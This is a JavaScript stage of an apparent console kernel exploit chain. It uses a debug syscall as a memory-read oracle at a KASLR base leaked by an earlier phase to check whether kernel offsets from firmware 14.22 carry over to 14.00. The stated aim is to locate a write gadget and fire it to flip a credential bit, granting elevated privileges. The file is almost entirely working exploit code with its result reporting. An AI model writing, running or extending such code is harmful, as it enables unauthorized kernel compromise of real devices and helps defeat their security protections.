// RVA-TRANSFER VALIDATOR, phase 2 (BATCH form — the only syscall mechanism that works on this
// payload: native_call-in-poc_main always fails stack-capture (saved_return=0x74 => CAPTURE_RETRY
// _EXHAUSTED), so syscalls MUST be poc_run batch entries read from result slots (mdbg_probe.js /
// devsweep.js pattern). Pairs with phase-1 mdbg_rvamatch.js, which leaked KERNEL_BASE this boot.
//
// Oracle: sys_mdbg_service(601) cmd 0x21 reads 2 bytes at an arbitrary addr via debug_rwmem
// (IDA-confirmed fault-safe) and RETURNS 0 iff those bytes == 0xCD41, else 35 (mapped, mismatch)
// or 14 (unmapped) — both surface as rax=-1 via cerror. So for a 14.22 .text offset whose bytes
// are CD 41, testing KERNEL_BASE + RVA on the 14.00 console:
//   slot == 0  => 14.00 also has CD41 here => AGREE (this RVA transfers 14.22 -> 14.00).
//   slot == -1 => mapped-but-different OR unmapped => NO-AGREE.
// A high AGREE count — especially among the anchors bracketing the F7/F15 write gadget (RVA
// 0x4277a0) — means the 14.22 RVA map transfers and the gadget can be fired at base+0x4277a0 to
// flip cred+0x60 bit 62. NON-DESTRUCTIVE (read-only oracle). Beacons: RVAM.
//
// The slide is per-boot, stable across User's-Guide reopens; BASE is the phase-1 leak this boot.
// If AGREE is 0 across the board, re-run phase-1 (mdbg_rvamatch.js) to check the console didn't
// reboot (new slide). cmd-0 liveness entry confirms sc601 is still callable this run.

const BASE = 0xffffffff94890000n; // phase-1 leak this boot (slide 0x14680000). RE-LEAK if rebooted.
const MDBG_SYS = 601;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

const GADGET_RVA = 0x4277a0;
const NEAR = [
  0x3b376c, 0x3bba11, 0x3bc7a8, 0x3bc980, 0x3be21a, 0x3be7fd, 0x3bf001, 0x3c2c01, 0x3ca26f, 0x3d909d,
  0x3dd4a0, 0x3f4211, 0x3fc346, 0x417ac0, 0x424434, 0x4318a6, 0x4318ae, 0x45f1e6, 0x466b87, 0x47738f,
  0x498b56, 0x4990bc, 0x4a629e,
];
const SPREAD = [
  0x279801, 0x2ae596, 0x2bfbc2, 0x2fc390, 0x30c319, 0x33475c, 0x3464ab, 0x360e6f, 0x37f0f0, 0x399cd3,
  0x4c6831, 0x4fbc56, 0x535f28, 0x580466, 0x5e7ac6, 0x605ab2, 0x624ca7, 0x676654, 0x6cdae4, 0x734c6c,
  0x758e6f, 0x788a8d, 0x7be0c8, 0x82f838, 0x892262, 0x8c62a2, 0x91550c, 0x929126, 0x96aad5, 0x9e37d5,
  0xa66ef3, 0xad5d73, 0xb12c10, 0xb4d6b7, 0xbe6ef6, 0xc15ad7, 0xc502b6, 0xc85195, 0xca5046, 0xcce1d5,
];

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const all = NEAR.concat(SPREAD); // index j -> slot j+1
  const calls = [];
  for (let j = 0; j < all.length; j++) {
    calls.push(poc_syscall(MDBG_SYS, [0x21, 0, BASE + BigInt(all[j])]));
  }
  // gadget-region probe (not a CD41 anchor): slot 0 only if gadget's first 2 bytes happen to be
  // CD41 (they are not: 55 48...), so expect -1 whether mapped or not — informational.
  const gadgetIdx = all.length;
  calls.push(poc_syscall(MDBG_SYS, [0x21, 0, BASE + BigInt(GADGET_RVA)]));
  // cmd-0 liveness: copyout *(td_proc+0x560); ret 0 => sc601 callable this run.
  const liveIdx = all.length + 1;
  const out8 = malloc(8);
  write64(out8, 0);
  calls.push(poc_syscall(MDBG_SYS, [0, out8, 0]));

  st = { nNear: NEAR.length, nSpread: SPREAD.length, all, gadgetIdx, liveIdx, out8_off: out8 - backing };
  return calls;
}

function poc_main() {
  if (!st) { beacon('RVAM', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);

  const live = slot(1 + st.liveIdx);
  const leakLo = stage_view.getUint32(st.out8_off, true) >>> 0;
  const leakHi = stage_view.getUint32(st.out8_off + 4, true) >>> 0;
  beacon('RVAM', `LIVENESS sc601_cmd0=${live} leak=0x${leakHi.toString(16).padStart(8, '0')}${leakLo.toString(16).padStart(8, '0')} (cmd0==0 => sc601 callable)`);
  flush_beacons();

  const g = slot(1 + st.gadgetIdx);
  beacon('RVAM', `gadget 0x4277a0 slot=${g} (0=cd41@gadget[unlikely]; -1=not-cd41; informational)`);
  flush_beacons();

  let nearA = 0, spreadA = 0;
  const nd = [], sd = [];
  for (let j = 0; j < st.all.length; j++) {
    const r = slot(1 + j);
    const agree = r === 0;
    if (j < st.nNear) { if (agree) nearA++; nd.push(`${st.all[j].toString(16)}:${agree ? 'A' : '.'}`); }
    else { if (agree) spreadA++; sd.push(`${st.all[j].toString(16)}:${agree ? 'A' : '.'}`); }
  }
  beacon('RVAM', `NEAR AGREE=${nearA}/${st.nNear} (${((nearA / st.nNear) * 100).toFixed(0)}%) :: ${nd.join(' ')}`);
  flush_beacons();
  beacon('RVAM', `SPREAD AGREE=${spreadA}/${st.nSpread} (${((spreadA / st.nSpread) * 100).toFixed(0)}%) :: ${sd.join(' ')}`);
  flush_beacons();
  const tot = nearA + spreadA, totn = st.nNear + st.nSpread;
  beacon('RVAM', `VERDICT AGREE=${tot}/${totn} (${((tot / totn) * 100).toFixed(0)}%). high => 14.22 RVA map transfers to 14.00 => fire F7/F15 at base+0x4277a0. AGREE=0 everywhere => re-run phase-1 (reboot changed slide?) or true non-transfer. A=cd41-match .=no`);
  flush_beacons();
}
